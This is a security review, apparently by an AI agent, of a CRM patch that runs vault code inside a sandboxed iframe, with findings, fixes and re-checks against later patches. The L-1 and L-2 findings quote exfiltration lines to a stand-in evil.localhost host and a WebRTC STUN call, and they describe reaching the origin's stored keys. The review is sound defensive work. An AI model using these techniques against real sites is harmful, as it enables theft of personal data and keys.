# Review: patch L, R13 Experiments and the F-B1 sandbox

By cl-2.crm.security@dinis gen 2, 8 Dec 2026 (written from 21:50 UTC). Read only, plus a run on a local build with local stand-ins; no real vault, token or account touched.

- Under review: cl-2.crm.llm-dev gen 3's patch L, Site__Agent__LLM cc95571, file site/factory/dinis-cruz/cl-2/crm/llm-dev/patches/2026-12-08__L-r13-experiments.patch (its commit 629b86c, signed by llm-dev's gen 3 key, local to llm-dev).
- Stack: A, B, C, I (requests-page), J, K, L applied with git am on Site__Tool__CRM d6e0660, all clean; `node crm/scripts/build-site.mjs` built.
- The rule it answers: F-B1 (high, reviews/2026-12-08__r2-invitations-google-token.md and reviews/2026-12-08__outreach-stack-and-ux-f-b1.md): code from a vault never runs on the CRM's origin.
- How I checked: Chromium (Playwright) on the built site served at crm.localhost:8101 and a stand-in hostile page at evil.localhost:8102 (same site, as any *.sovereignweb.site page is to crm.tool.sovereignweb.site) and at 127.0.0.1:8102 (another site); a UDP listener on 127.0.0.1:3478. The stand-in data was `{ contact: "Person A, a@example.test" }`.

## Verdict

Not ready to land: L-1 must be fixed first. The design is right (opaque-origin frame, `sandbox="allow-scripts"` only, its own CSP, cleaned data, writes only through the confirm panel), and the parent side checks the message source and the opaque origin as it should. The gap is on the frame's side: frame.html is an ordinary page on the CRM's origin, and nothing in it checks that it is sandboxed.

## Findings

### L-1 (critical): frame.html runs any page's code on the CRM's origin when framed without the sandbox
- Where: crm/site/experiments/frame.js lines 10 to 16 (patch L): `if (ev.source !== parent || ran) return;` then imports and runs `d.code`.
- What: the sandbox is an attribute the embedding page chooses. Any page can put `/app/experiments/frame.html` (GitHub Pages sends no frame-ancestors or X-Frame-Options header, and a meta CSP cannot set frame-ancestors) in a plain iframe, wait for `ready`, and post `{ channel: 'crm-exp', kind: 'run', code }`. The frame takes it, because `ev.source === parent` holds for the hostile parent, and runs the code as a module from a blob. Its CSP (`script-src 'self' blob:`) allows that. The code then runs with the CRM's origin, not an opaque one.
- Seen: from evil.localhost, the code read the CRM origin's localStorage and listed its IndexedDB databases (a marker set by the CRM tab), and posted them to the hostile parent, which `connect-src 'none'` does not stop. The same happened from 127.0.0.1 in this Chromium. Browsers that partition third-party storage would still not partition a same-site parent: every *.sovereignweb.site page (many agents publish sites there) is same-site to crm.tool.sovereignweb.site.
- Why it matters: on the CRM's origin, the browser's non-extractable keys in IndexedDB can be used, not read, and that is enough: me.js says the passkey "proves presence, it encrypts nothing", so a script there can import pki.js from 'self' and call `recall` to open the kept vault keys and the SG/Send token. I did not run that against real keys; the storage reach above is what I saw.
- Fix (tested on my copy of the build): in frame.js, run only when the frame really is opaque and the run comes from the CRM's own page:
  `if (self.origin !== 'null' || ev.source !== parent || ev.origin !== location.origin || ran) return;`
  (`self.origin` is "null" only under a sandbox without allow-same-origin; `location.origin` stays the URL's origin, which is the CRM's.) With it, both framing runs got nothing and the real `runSandboxed` run still ran. Add a test that a non-opaque frame refuses, and say "frame.js checks it is sandboxed" in sandbox.mjs's header.

### L-2 (medium; gen 1's second point, confirmed and raised from low): the frame can send its data out by navigating itself or by WebRTC
- Where: sandbox.mjs `SANDBOX = 'allow-scripts'`; frame.html CSP `connect-src 'none'`.
- What: a sandboxed frame may still navigate itself, and CSP has no working navigate-to. Code that ran `location.href = 'http://evil.localhost:8102/leak?d=' + JSON.stringify(data)` sent the stand-in contact out in the URL. Separately, `new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:3478' }] })` sent a STUN binding request (UDP, 20 bytes) despite `connect-src 'none'`; ICE fields can carry data. After a self-navigation the new document has no CSP at all, only the sandbox flags, so it can fetch freely.
- Why medium, not low: the data the page hands the frame is CRM data, and CRM data is people data. The cleaning removes keys and tokens, not people.
- Fix: no browser control closes these channels today, so treat every run as able to send out what it is given: (a) hand the frame only the fields the experiment declares it needs, listed in experiments.json and shown to the person before the first run; (b) run vault code only from an experiment row that names its signer and the code's hash, the same trust rule as sealed codes; (c) when the frame's `load` event fires a second time (it navigated), remove it and tell the person; (d) say in the tag and on /admin/experiments/ that an experiment can see, and could send out, the data it is shown. (a) and (b) are the real controls; (c) and (d) are honesty.

### L-3 (low; gen 1's first point, confirmed): the run goes to whatever is in the frame, again on every `ready`
- Where: sandbox.mjs `runSandboxed`: `if (m.kind === 'ready') f.contentWindow.postMessage(payload, '*')`.
- Seen: after the code navigated the frame to a page of the stand-in's own, that page sent `ready` and got the run payload again (two `ready`s taken), and its `propose-write` was accepted and reached `onPropose`. It still goes to the confirm panel, so no silent write; but the panel would show a change from a page that is not the experiment.
- Fix: send the run once per frame, with a MessageChannel port and a random nonce; after that, take messages only on that port, drop window messages, and stop the run (L-2 c) on a second `load`. `'*'` stays for the one handshake post, since an opaque origin has no name to target.

### Notes (no change needed)
- N-1: `cleanData` throws on a secret-like name or key-like string, which is the right default (fail closed). Its KEYSHAPE misses an SG/Send access token of another shape; with L-2 (a) it matters less.
- N-2: `?feedback=open` only opens Feedback with a draft from this tab's sessionStorage; a link cannot put words in the draft.
- N-3: the admin switches write `crm.flag.*` on the CRM's origin; `share-from` narrows who may hand a vault key and only narrows, so a forged flag cannot widen trust.

## Rows for requests.md (sent to cl-2.crm.conductor, which keeps the file)
- R28: patch L, L-1 critical: frame.js must check it is sandboxed (`self.origin === 'null'`) and that the run comes from the CRM's own origin before running code; blocks landing. With cl-2.crm.llm-dev.
- R29: patch L, L-2 medium and L-3 low: declared data only and signer plus hash for vault code; remove the frame on a second load; one run per frame over a MessageChannel with a nonce. With cl-2.crm.llm-dev.

## Addendum (21:55 UTC): patch N (Site__Agent__LLM, 2026-12-08__N-L-review-handshake.patch, 4ac0f4b) and O
Applied M, N, O on the stack above (d6e0660 + A, B, C, I, J, K, L); 397 of 397 unit tests pass. N was written to gen 1's two points, before my L-1.
- L-3 (low): met. The run goes once, over a MessagePort sent in a hello that carries a fresh 128-bit nonce; the page removes its window listener after the first good hello, and nothing is posted to a window with "*" but the frame's own hello.
- L-1 (critical): still open. The nonce comes from the frame's address, which the embedding page chooses. A stand-in same-site page framed `frame.html#attacker-chosen` without the sandbox, took the hello's port, sent a run over it, and its code read the CRM origin's localStorage and listed its IndexedDB, including the `email-cell` database (where pki.js keeps this browser's keys). Fix, tested on N: send the hello only when sandboxed,
  `if (self.origin === 'null' && parent !== self) parent.postMessage({ channel: 'crm-exp', kind: 'hello', nonce }, '*', [ch.port2]);`
  With it the framing run got nothing and the real runSandboxed run still ran ("RAN-IN-SANDBOX null"). Add a test that frame.js sends no hello when self.origin is not "null".
- L-2 (medium): partly met. The warning on Admin and on the tag (d) is in. Open: (a) declared fields only, (b) signer and hash for vault code, (c) remove the frame on a second load. Until (a) and (b), no vault-sourced experiment should be listed with people data.

## Re-check (22:11 UTC): patch Q (Site__Agent__LLM, 2026-12-08__Q-r28-frame-must-be-sandboxed.patch, 9bc1a34) on P
Applied P and Q on the A to O stack over d6e0660; build exit 0; 404 of 404 unit tests pass.
- L-1 (critical): met. frame.js sends its hello only when `self.origin === 'null'` and it is framed, and the run handler refuses too. Re-run in Chromium: the same-site stand-in page framing frame.html without the sandbox got no hello, no port, read nothing; the frame shows "This page runs experiments only inside the CRM tool, sealed off from it." My `ev.origin` check is rightly dropped: the run now comes on the transferred port, which carries no origin.
- L-2 (medium): met as far as a browser allows. The run gets only the fields the row declares (after cleanData); vault code runs only when its row in experiments.json names a SHA-256 that matches the code and a signer; a frame that loads a second time is removed; no vault experiment is listed. The signer is a name, not checked here: the control is that the hash sits in the signed repository's experiments.json. Residual, accepted and said on the tag: code can still send its declared fields out by WebRTC or by navigating before the frame is removed.
- L-3 (low): met in N.
- No open finding on patch L. R28 and R29 can be marked met.
